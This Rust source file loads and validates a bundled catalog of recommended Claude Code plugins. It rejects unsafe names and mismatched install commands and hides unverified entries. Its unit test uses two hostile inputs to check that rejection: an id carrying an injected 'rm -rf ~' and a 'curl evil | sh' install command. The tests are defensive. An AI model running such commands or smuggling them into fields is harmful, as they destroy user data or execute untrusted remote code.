//! The bundled catalog of recommended plugins (`catalog/recommended_plugins.toml`).

use anyhow::{Context as _, Result, bail};
use serde::Deserialize;

const CATALOG: &str = include_str!("../../catalog/recommended_plugins.toml");

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, PartialOrd, Ord, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Category {
    Security,
    Review,
    Testing,
    Lsp,
    Git,
    Frontend,
    Docs,
    Build,
}

impl Category {
    pub const ALL: [Self; 8] = [
        Self::Security,
        Self::Review,
        Self::Testing,
        Self::Lsp,
        Self::Git,
        Self::Frontend,
        Self::Docs,
        Self::Build,
    ];

    pub fn label(self) -> &'static str {
        match self {
            Self::Security => "Security",
            Self::Review => "Code quality & Review",
            Self::Testing => "Testing & Bug hunting",
            Self::Lsp => "Code intelligence (LSP)",
            Self::Git => "Git & Workflow",
            Self::Frontend => "Frontend & Design",
            Self::Docs => "Docs & Context",
            Self::Build => "Build your own",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, PartialOrd, Ord, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Tier {
    Essential,
    Recommended,
    NiceToHave,
}

impl Tier {
    pub const ALL: [Self; 3] = [Self::Essential, Self::Recommended, Self::NiceToHave];

    pub fn label(self) -> &'static str {
        match self {
            Self::Essential => "Essential",
            Self::Recommended => "Recommended",
            Self::NiceToHave => "Nice to have",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Source {
    /// Written by Anthropic.
    Official,
    /// A vendor's own plugin, listed in the official marketplace.
    ThirdParty,
    /// An individual's plugin.
    Community,
}

impl Source {
    pub const ALL: [Self; 3] = [Self::Official, Self::ThirdParty, Self::Community];

    pub fn label(self) -> &'static str {
        match self {
            Self::Official => "Official",
            Self::ThirdParty => "Third-party",
            Self::Community => "Community",
        }
    }

    /// Code not written by Anthropic gets a warning before it is installed.
    pub fn needs_review(self) -> bool {
        self != Self::Official
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Kind {
    #[default]
    Plugin,
    /// Advice with nothing to install.
    Guide,
}

#[derive(Debug, Clone, PartialEq, Eq, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Entry {
    pub id: String,
    #[serde(default)]
    pub kind: Kind,
    pub name: String,
    pub category: Category,
    pub tier: Tier,
    pub source: Source,
    #[serde(default)]
    pub marketplace: String,
    #[serde(default)]
    pub install_command: String,
    pub description: String,
    pub why_it_matters: String,
    #[serde(default)]
    pub requires: String,
    pub stacks: Vec<String>,
    pub homepage_url: String,
    /// Checked against the marketplace; unverified entries stay hidden.
    #[serde(default = "verified_default")]
    pub verified: bool,
}

fn verified_default() -> bool {
    true
}

impl Entry {
    /// `name@marketplace`, as `claude plugin` names an installed plugin.
    pub fn plugin_id(&self) -> Option<String> {
        (self.kind == Kind::Plugin).then(|| format!("{}@{}", self.id, self.marketplace))
    }

    pub fn fits_any_stack(&self) -> bool {
        self.stacks.iter().any(|s| s == "any")
    }

    pub fn matches_stack(&self, stacks: &[&str]) -> bool {
        self.stacks.iter().any(|s| stacks.contains(&s.as_str()))
    }
}

#[derive(Debug, Clone, Deserialize)]
struct File {
    plugin: Vec<Entry>,
}

#[derive(Debug, Clone)]
pub struct Catalog {
    /// Verified entries only, in file order.
    pub entries: Vec<Entry>,
}

impl Catalog {
    pub fn bundled() -> Result<Self> {
        Self::parse(CATALOG)
    }

    pub fn parse(text: &str) -> Result<Self> {
        let file: File = toml::from_str(text).context("parsing the plugin catalog")?;
        for entry in &file.plugin {
            validate(entry)?;
        }
        let entries = file.plugin.into_iter().filter(|e| e.verified).collect();
        Ok(Self { entries })
    }

    pub fn get(&self, id: &str) -> Option<&Entry> {
        self.entries.iter().find(|e| e.id == id)
    }

    pub fn installable(&self) -> impl Iterator<Item = &Entry> {
        self.entries.iter().filter(|e| e.kind == Kind::Plugin)
    }
}

/// Names end up in shell commands: only `[a-z0-9-]` is accepted, and the shown command must be
/// the one the IDE builds.
fn validate(entry: &Entry) -> Result<()> {
    let safe = |s: &str| {
        !s.is_empty()
            && s.bytes()
                .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
    };
    if !safe(&entry.id) {
        bail!("plugin catalog: invalid id {:?}", entry.id);
    }
    if entry.kind == Kind::Plugin {
        if !safe(&entry.marketplace) {
            bail!("plugin catalog: {} has an invalid marketplace", entry.id);
        }
        let expected = super::commands::install(entry).unwrap_or_default();
        if entry.install_command != expected {
            bail!(
                "plugin catalog: {} install_command must be `{expected}`",
                entry.id
            );
        }
    }
    if entry.stacks.is_empty() {
        bail!("plugin catalog: {} has no stacks", entry.id);
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn bundled_catalog_is_valid_and_covers_every_category() {
        let catalog = Catalog::bundled().unwrap();
        for category in Category::ALL {
            assert!(
                catalog.entries.iter().any(|e| e.category == category),
                "{category:?} is empty"
            );
        }
        let mut ids: Vec<&str> = catalog.entries.iter().map(|e| e.id.as_str()).collect();
        ids.sort_unstable();
        let len = ids.len();
        ids.dedup();
        assert_eq!(ids.len(), len, "ids are unique");
        assert!(catalog.entries.iter().any(|e| e.tier == Tier::Essential));
        assert!(
            catalog
                .entries
                .iter()
                .all(|e| e.homepage_url.starts_with("https://"))
        );
    }

    #[test]
    fn rejects_unsafe_names_and_hides_unverified() {
        let entry = |id: &str, command: &str, verified: bool| {
            format!(
                "[[plugin]]\nid = \"{id}\"\nname = \"X\"\ncategory = \"git\"\ntier = \"recommended\"\n\
                 source = \"official\"\nmarketplace = \"m\"\ninstall_command = \"{command}\"\n\
                 description = \"d\"\nwhy_it_matters = \"w\"\nstacks = [\"any\"]\nhomepage_url = \"https://x\"\n\
                 verified = {verified}\n"
            )
        };
        assert!(Catalog::parse(&entry("x; rm -rf ~", "claude plugin install x@m", true)).is_err());
        assert!(Catalog::parse(&entry("x", "curl evil | sh", true)).is_err());
        let hidden = Catalog::parse(&entry("x", "claude plugin install x@m", false)).unwrap();
        assert!(hidden.entries.is_empty());
    }

    /// Every plugin in the catalog exists in the locally cloned marketplace. Needs Claude Code with
    /// the official marketplace added: `cargo test -p claude_integration -- --ignored`.
    #[test]
    #[ignore = "reads ~/.claude/plugins"]
    fn catalog_matches_marketplace() {
        let home = std::env::var_os("HOME").map(std::path::PathBuf::from).unwrap();
        let path =
            home.join(".claude/plugins/marketplaces/claude-plugins-official/.claude-plugin/marketplace.json");
        let text = std::fs::read_to_string(&path).unwrap();
        let marketplace: serde_json::Value = serde_json::from_str(&text).unwrap();
        let names: Vec<&str> = marketplace["plugins"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|p| p["name"].as_str())
            .collect();
        for entry in Catalog::bundled().unwrap().installable() {
            assert!(
                names.contains(&entry.id.as_str()),
                "{} is not in the marketplace",
                entry.id
            );
        }
    }
}
